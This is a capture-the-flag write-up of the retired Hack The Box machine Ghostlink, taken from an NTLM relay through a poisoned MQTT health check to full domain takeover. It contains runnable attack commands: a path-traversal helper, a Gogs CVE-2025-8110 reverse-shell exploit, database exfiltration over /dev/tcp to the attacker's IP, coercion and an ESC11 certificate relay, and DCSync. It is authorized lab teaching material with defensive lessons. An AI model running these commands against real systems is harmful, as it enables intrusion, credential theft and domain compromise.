---
title: "Hack The Box — Ghostlink"
summary: "Ghostlink turns an anonymous MQTT health check into NTLM relay, KeePass recovery, Gogs RCE, and an ESC11 certificate relay that compromises the domain."
platform: "Hack The Box"
contentType: "machine"
publicationPolicy: "retired"
difficulty: "Hard"
os: "Windows"
solvedAt: 2026-12-26
publishedAt: 2026-12-26T02:03:00+02:00
tags:
  - mqtt
  - ntlm-relay
  - path-traversal
  - keepass
  - gogs
  - active-directory
  - adcs
  - esc11
  - dcsync
tools:
  - Nmap
  - Mosquitto
  - Ghostsurf
  - KeePassXC
  - Hashcat
  - Chisel
  - Certipy
  - Impacket
  - DFSCoerce
  - Evil-WinRM
cves:
  - CVE-2025-8110
htbUrl: "https://app.hackthebox.com/machines/Ghostlink"
cover: "/images/writeups/hackthebox/machines/ghostlink/cover.png"
coverAlt: "Ghostlink machine artwork showing two white ghosts inside a red ring"
featured: false
draft: false
---

> This write-up covers the authorized, retired [Ghostlink machine](https://app.hackthebox.com/machines/Ghostlink). Hack The Box shows its official write-up as available. Flags, passwords, hashes, tokens, and VPN addresses are omitted; obtain them from your own instance.

## Executive summary

An anonymous MQTT broker lets us replace a retained health-check URL. The Windows worker then authenticates to our listener, and we relay its NTLM exchange to an internal file-sharing application. A double-encoded path traversal in that application exposes the service account's registry hive. Its recent-file artifacts lead to a ZIP containing a KeePass database and key file, which provide access to Gogs. CVE-2025-8110 gives a shell on the Gogs host; its SQLite database yields a crackable local and domain user's password. Finally, a tunnel to the internal network, DFSCoerce, and an AD CS ESC11 relay produce a domain-controller certificate. Certificate authentication and DCSync lead to Administrator access.

## Target information

| Item | Value |
| --- | --- |
| Target | Ghostlink |
| Platform | Hack The Box, [machine profile](https://app.hackthebox.com/machines/Ghostlink) |
| Difficulty | Hard |
| Operating system | Windows domain controller, with an internal Linux Gogs host |
| Domain | `ghostlink.htb` |
| Public attack surface | IIS on TCP/80 and anonymous MQTT on TCP/1883, alongside domain services |
| Internal applications | `gpz-op26-secure.ghostlink.htb` and `gpz-op26-toolkits.ghostlink.htb` |

The public IP and your VPN IP change between instances. Set them in your Kali shell before using the examples. The internal CA endpoint we reached through the Gogs host was `172.16.20.10`; confirm it in your own enumeration.

```bash
export TARGET_IP='<MACHINE_IP>'
export KALI_IP='<YOUR_TUN0_IP>'
mkdir -p evidence work scans
```

## Enumeration

### Find the control plane

```bash
sudo nmap -Pn -sC -sV -p- "$TARGET_IP" -oA scans/ghostlink-full
curl --noproxy '*' -sSI --max-time 15 "http://$TARGET_IP/"
mosquitto_sub -h "$TARGET_IP" -p 1883 -t 'GhostProtocolZero/#' -v
```

The root web page is an IIS landing page containing a looping video; it does not expose the application flow. MQTT is more useful. Its telemetry names the secure file-sharing application and a Gogs service. The retained topic <code>GhostProtocolZero/<wbr>systems/<wbr>node/<wbr>secureshare/<wbr>healthcheck</code> contains a `telemetry.url` field consumed by a Windows health-check worker. The secure application challenges with NTLM.

Map the virtual hosts to the spawned machine's edge IP, then verify the HTTP challenge:

```bash
printf '%s ghostlink.htb dc01.ghostlink.htb gpz-op26-secure.ghostlink.htb gpz-op26-toolkits.ghostlink.htb\n' \
  "$TARGET_IP" | sudo tee -a /etc/hosts
curl --noproxy '*' -sSI http://gpz-op26-secure.ghostlink.htb/
```

The significant observation is `WWW-Authenticate: NTLM`. It provides a relay destination for the account used by the health-check worker.

### Preserve the retained message

Changing a retained MQTT message affects later health checks. Save the original JSON so it can be restored:

```bash
export TOPIC='GhostProtocolZero/systems/node/secureshare/healthcheck'
mosquitto_sub -h "$TARGET_IP" -p 1883 -t "$TOPIC" -C 1 \
  > evidence/healthcheck-original.json
jq . evidence/healthcheck-original.json
```

## Initial access

### Relay the health-check identity

We used [Ghostsurf](https://github.com/senderend/ghostsurf), an HTTP NTLM relay tool whose `-k` mode keeps IIS kernel-mode authentication from invalidating the reused connection. In one terminal:

```bash
git clone https://github.com/senderend/ghostsurf.git work/ghostsurf
cd work/ghostsurf
./ghostsurf -t http://gpz-op26-secure.ghostlink.htb \
  -k -r --http-port 8888 --no-smb-server
```

In another terminal, modify only the URL field and publish the replacement as a retained message:

```bash
jq -c --arg url "http://${KALI_IP}:8888/healthcheck" \
  '.telemetry.url = $url' evidence/healthcheck-original.json \
  > work/healthcheck-relay.json

mosquitto_pub -h "$TARGET_IP" -p 1883 -t "$TOPIC" \
  -f work/healthcheck-relay.json -q 1 -r
```

The worker authenticated as `GHOSTLINK/SVC_CANARY`. Ghostsurf reported a successful relay and added an HTTP session on `127.0.0.1:1080`. Check `socks` in its console, then test a normal page request:

```bash
curl --noproxy '' --proxy socks5h://127.0.0.1:1080 \
  -sS -i --max-time 20 \
  http://gpz-op26-secure.ghostlink.htb/ \
  -o evidence/secureshare-root.txt
head -n 12 evidence/secureshare-root.txt
```

A valid session returns the Secure Operations Channel page. Ghostsurf's separate anonymous probe for public assets matters here: using an ordinary `ntlmrelayx` SOCKS session initially produced one `200` response followed by `401` responses as IIS lost the authenticated connection state.

### Read outside the download directory

The authenticated application exposes `/api/download/<name>`. We verified that seven double-encoded `..\` segments followed by a Windows path could read `C:\Windows\win.ini`. Each traversal segment is `%252e%252e%255c`. The response contained the expected `[fonts]` and `[extensions]` sections, establishing a file read rather than a misleading status code.

Use the following helper for the files in this path. It leaves the traversal bytes intact and encodes Windows separators in the suffix:

```bash
download_file() {
  local relative_path="$1" output="$2" encoded
  encoded=$(python3 -c \
    'import sys; print("%252e%252e%255c" * 7 + sys.argv[1].replace("\\", "%255c"))' \
    "$relative_path")
  curl --noproxy '' --proxy socks5h://127.0.0.1:1080 \
    --path-as-is -fsS --max-time 60 \
    "http://gpz-op26-secure.ghostlink.htb/api/download/$encoded" \
    -o "$output"
}

download_file 'windows\win.ini' evidence/win.ini
head evidence/win.ini
download_file 'users\svc_canary\ntuser.dat' evidence/ntuser.dat
file evidence/ntuser.dat
```

The downloaded `ntuser.dat` was a Windows registry hive. Its recent-document strings included `db.zip`. A recent shortcut revealed the full path to that archive:

```bash
strings -el evidence/ntuser.dat | rg -i 'db\.zip'
download_file 'users\svc_canary\AppData\Roaming\Microsoft\Windows\Recent\db.zip.lnk' \
  evidence/db.zip.lnk
strings -el evidence/db.zip.lnk | rg -i 'db\.zip|Operations|Management'
```

The shortcut pointed to <code>C:&#92;Users&#92;<wbr>svc_canary&#92;<wbr>Documents&#92;<wbr>Operations&#92;<wbr>Management&#92;<wbr>db.zip</code>. Download and inspect it:

```bash
download_file 'users\svc_canary\Documents\Operations\Management\db.zip' evidence/db.zip
unzip -t evidence/db.zip
unzip -l evidence/db.zip
unzip -j evidence/db.zip 'db.kdbx' '.key.keyx' -d evidence/keepass
```

Open `db.kdbx` in KeePassXC and select `.key.keyx` as the key file. The **Toolkits Repository** group contains a Gogs account for `vroth`. The recovered password is intentionally omitted here; read it in your own database. A password-policy note in the database also helps narrow the later Gogs hash search.

### Exploit the Gogs symlink write

After signing in as `vroth` at `gpz-op26-toolkits.ghostlink.htb`, we used [CVE-2025-8110](https://github.com/gogs/gogs/security/advisories/GHSA-gg64-xxr9-qhjp). Gogs accepted a committed symlink to `.git/config`, then its PutContents API wrote through that link. A modified `core.sshCommand` in the Git config executed during a later Git operation, giving a shell as the Gogs service account `git`.

The [PoC used in this lab](https://github.com/godylockz/CVE-2025-8110) automates repository creation, token use, symlink commit, config write, and the callback. Start a listener, then run it with the password prompt so the password stays out of shell history:

```bash
git clone https://github.com/godylockz/CVE-2025-8110.git work/CVE-2025-8110
python3 -m venv work/CVE-2025-8110/.venv
work/CVE-2025-8110/.venv/bin/pip install requests

# Terminal A
nc -lvnp 4444

# Terminal B
work/CVE-2025-8110/.venv/bin/python work/CVE-2025-8110/gogs_rce.py \
  --url http://gpz-op26-toolkits.ghostlink.htb \
  --username vroth --reverse-shell "${KALI_IP}:4444" -v
```

Verify `id` and `hostname` in the callback. An HTTP `500` from the API alone does not establish code execution; the shell does.

### Move from `git` to `nvirelli`

The Gogs service could read its SQLite database at `/opt/gogs/data/gogs.db`. Transfer a copy to Kali and validate it:

```bash
# Kali: start first
nc -lvnp 4445 > evidence/gogs.db

# Gogs shell: replace the address with your VPN IP
cat /opt/gogs/data/gogs.db > /dev/tcp/<YOUR_TUN0_IP>/4445

# Kali
file evidence/gogs.db
sqlite3 evidence/gogs.db 'PRAGMA integrity_check;'
sqlite3 evidence/gogs.db \
  "SELECT name, passwd, salt FROM user WHERE name='nvirelli';"
```

The account used PBKDF2-HMAC-SHA256 with 10,000 iterations. Convert its hex digest and text salt into Hashcat mode `10900` format without printing the resulting hash in the write-up:

```bash
python3 - <<'PY' > evidence/nvirelli.hash
import base64, sqlite3
db = sqlite3.connect('evidence/gogs.db')
digest, salt = db.execute(
    "SELECT passwd, salt FROM user WHERE name = ?", ('nvirelli',)
).fetchone()
b64 = lambda value: base64.b64encode(value).decode()
print(f'sha256:10000:{b64(salt.encode())}:{b64(bytes.fromhex(digest))}')
PY

awk 'length($0) >= 20' /usr/share/wordlists/rockyou.txt \
  > work/rockyou-20-plus.txt
hashcat -m 10900 evidence/nvirelli.hash work/rockyou-20-plus.txt
```

The recovered password worked for both the Linux account and the domain identity. From the `git` shell, `su nvirelli` gave the interactive user foothold. The user flag was in `/home/nvirelli/user.txt`; its value is omitted.

## Privilege escalation

### Pivot to the internal CA

From the Gogs host, a Chisel reverse SOCKS tunnel made `172.16.20.10` reachable from Kali. Transfer a Chisel binary suitable for the Gogs host, then start the server and client:

```bash
# Kali
chisel server --port 9001 --reverse --socks5

# Gogs host
./chisel client <YOUR_TUN0_IP>:9001 R:1081:socks
```

Configure ProxyChains on Kali and verify the internal web endpoint:

```bash
cat > work/proxychains-ghostlink.conf <<'EOF'
strict_chain
proxy_dns
[ProxyList]
socks5 127.0.0.1 1081
EOF

curl --noproxy '' --proxy socks5h://127.0.0.1:1081 \
  -sSI --max-time 15 http://172.16.20.10/
```

A `401` from the internal IIS service confirms reachability. With the `nvirelli` domain password, Certipy identified the CA `ghostlink-GPZ-OP26-SECURE-CA` and reported that encryption was **not enforced for ICPR requests**, the [ESC11](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation) condition:

```bash
printf 'nvirelli password: '; read -rs NVIRELLI_PASS; printf '\n'
proxychains4 -q -f work/proxychains-ghostlink.conf certipy-ad find \
  -u 'nvirelli@ghostlink.htb' -p "$NVIRELLI_PASS" \
  -dc-ip "$TARGET_IP" -vulnerable -stdout
```

### Coerce `DC01$` and relay to AD CS

Run the relay listener on Kali. `proxychains4` routes its outbound RPC connection through the Chisel tunnel; `-interface` binds its inbound SMB listener to your VPN address. We used the `DomainController` template to request a certificate for the relayed computer account.

```bash
(
  cd evidence
  sudo proxychains4 -q -f ../work/proxychains-ghostlink.conf \
    certipy-ad relay -target 'rpc://172.16.20.10' \
    -ca 'ghostlink-GPZ-OP26-SECURE-CA' \
    -template DomainController -interface "$KALI_IP" -port 445 \
    -out DC01.pfx
)
```

In a second Kali terminal at the project root, use [DFSCoerce](https://github.com/Wh04m1001/DFSCoerce) to make the DC authenticate to the listener. Set `KALI_IP` and `NVIRELLI_PASS` in that terminal too:

```bash
git clone https://github.com/Wh04m1001/DFSCoerce.git work/DFSCoerce
python3 work/DFSCoerce/dfscoerce.py \
  -u nvirelli -p "$NVIRELLI_PASS" -d ghostlink.htb \
  "$KALI_IP" dc01.ghostlink.htb
```

DFSCoerce ended with `ERROR_BAD_NETPATH`, but the relay log showed `GHOSTLINK/DC01$ ... SUCCEED`, a certificate request ID, and `Wrote certificate and private key to 'DC01.pfx'`. The local error is expected after the forced network access; the issued PFX is the success criterion.

On our Kali image, Certipy 5.1.0 raised `ADCSRPCAttackClient.__init__() ... 7 were given` after successful authentication. The [upstream `main` branch](https://github.com/ly4k/Certipy/blob/main/certipy/commands/relay.py) accepts the additional Impacket arguments. If you hit the same error, stop the relay, clone the current Certipy source, and rerun only the relay command with that package ahead of the installed one:

```bash
git clone --depth 1 https://github.com/ly4k/Certipy.git work/Certipy-main
(
  cd evidence
  sudo env PYTHONPATH="$PWD/../work/Certipy-main" \
    proxychains4 -q -f ../work/proxychains-ghostlink.conf \
    certipy-ad relay -target 'rpc://172.16.20.10' \
    -ca 'ghostlink-GPZ-OP26-SECURE-CA' \
    -template DomainController -interface "$KALI_IP" -port 445 \
    -out DC01.pfx
)
```

Trigger DFSCoerce again after the fixed listener starts. From the project root, `evidence/DC01.pfx` is the resulting file.

### Authenticate as the DC and replicate Administrator

The PFX was created by a root-owned listener, so make it readable only by the Kali account. Certipy's `auth` command obtains a TGT and reports the `DC01$` `LM:NT` pair:

```bash
sudo chown kali:kali evidence/DC01.pfx
chmod 600 evidence/DC01.pfx
certipy-ad auth -pfx evidence/DC01.pfx -username 'DC01$' \
  -domain ghostlink.htb -dc-ip "$TARGET_IP"
```

If Kerberos returns `KRB_AP_ERR_SKEW`, synchronize the Kali VM with the DC, then immediately retry. We used `sudo timedatectl set-ntp false` followed by `sudo ntpdate -u "$TARGET_IP"`.

Feed the complete `LM:NT` pair to Impacket. Do not prepend another colon: that would create three fields and cause `ValueError: too many values to unpack`.

```bash
printf 'DC01 LM:NT hash: '; read -rs DC_HASH; printf '\n'
impacket-secretsdump "ghostlink.htb/DC01\$@${TARGET_IP}" \
  -dc-ip "$TARGET_IP" -hashes "$DC_HASH" \
  -just-dc-user Administrator
```

The `Administrator:500:LM:NT` line supplies the fourth field, the Administrator NT hash. Use that single 32-character value for WinRM:

```bash
printf 'Administrator NT hash: '; read -rs ADMIN_NT; printf '\n'
evil-winrm -i "$TARGET_IP" -u Administrator -H "$ADMIN_NT"
```

The resulting PowerShell session could read <code>C:&#92;Users&#92;<wbr>Administrator&#92;<wbr>Desktop&#92;<wbr>root.txt</code>. The flag is intentionally omitted.

Restore the original retained health-check message and normal time synchronization when finished:

```bash
mosquitto_pub -h "$TARGET_IP" -p 1883 -t "$TOPIC" \
  -f evidence/healthcheck-original.json -q 1 -r
sudo timedatectl set-ntp true
```

## What did not work

- The IIS landing page did not expose a path into the internal applications. MQTT telemetry did.
- A basic `ntlmrelayx` HTTP SOCKS session returned a page once, then `401` on later requests. Ghostsurf's IIS kernel-mode workaround kept the relay usable across requests.
- Initial coercion attempts with Coercer and PrinterBug did not produce the required DC callback. DFSCoerce over `\PIPE\netdfs` did.
- Impacket's RPC relay authenticated `DC01$` but failed while generating a CSR because its installed `OpenSSL.crypto` lacked `X509Req`. Certipy's relay produced the PFX after using its fixed upstream class signature.
- The first `certipy-ad auth` failed on Kerberos clock skew. Synchronizing the Kali VM with the DC resolved it.

## Attack path

1. Enumerate IIS and anonymous MQTT; identify the retained secure-share health check.
2. Replace its URL, relay `SVC_CANARY` NTLM to the internal share, and use Ghostsurf's HTTP SOCKS session.
3. Exploit double-encoded traversal to read the registry hive, shortcut, and KeePass ZIP.
4. Use the Gogs account from KeePass to exploit CVE-2025-8110 and obtain a `git` shell.
5. Crack the Gogs database entry for `nvirelli`, then read the user flag as that local account.
6. Pivot to AD CS, coerce `DC01$`, and exploit ESC11 to obtain a DC certificate.
7. Authenticate with the certificate, replicate the Administrator hash, and read the root flag over WinRM.

## Lessons learned

- A retained MQTT message is a control plane when workers trust its destination URL. Require broker authentication, topic ACLs, and an allowlist for health-check targets.
- NTLM authentication can be relayed even when the response is not useful to crack. Restrict NTLM and enforce protections appropriate to each protocol endpoint.
- Normalize and validate download paths **after** decoding, and verify that the resolved path remains inside the intended storage root.
- Keep password databases and their key files in separate protected locations. Registry recent-file artifacts can reveal where operators stored them.
- Upgrade Gogs beyond the vulnerable release and review repository content APIs for symlink resolution outside the working tree.
- AD CS RPC requests need enforced encryption. Audit enrollment templates and machine-authentication coercion paths together.

## References

- [Hack The Box: Ghostlink machine profile](https://app.hackthebox.com/machines/Ghostlink)
- [Ghostsurf documentation and IIS workaround](https://github.com/senderend/ghostsurf)
- [Gogs CVE-2025-8110 advisory](https://github.com/gogs/gogs/security/advisories/GHSA-gg64-xxr9-qhjp)
- [CVE-2025-8110 PoC used in the lab](https://github.com/godylockz/CVE-2025-8110)
- [Certipy: AD CS privilege escalation and ESC11](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation)
- [DFSCoerce](https://github.com/Wh04m1001/DFSCoerce)
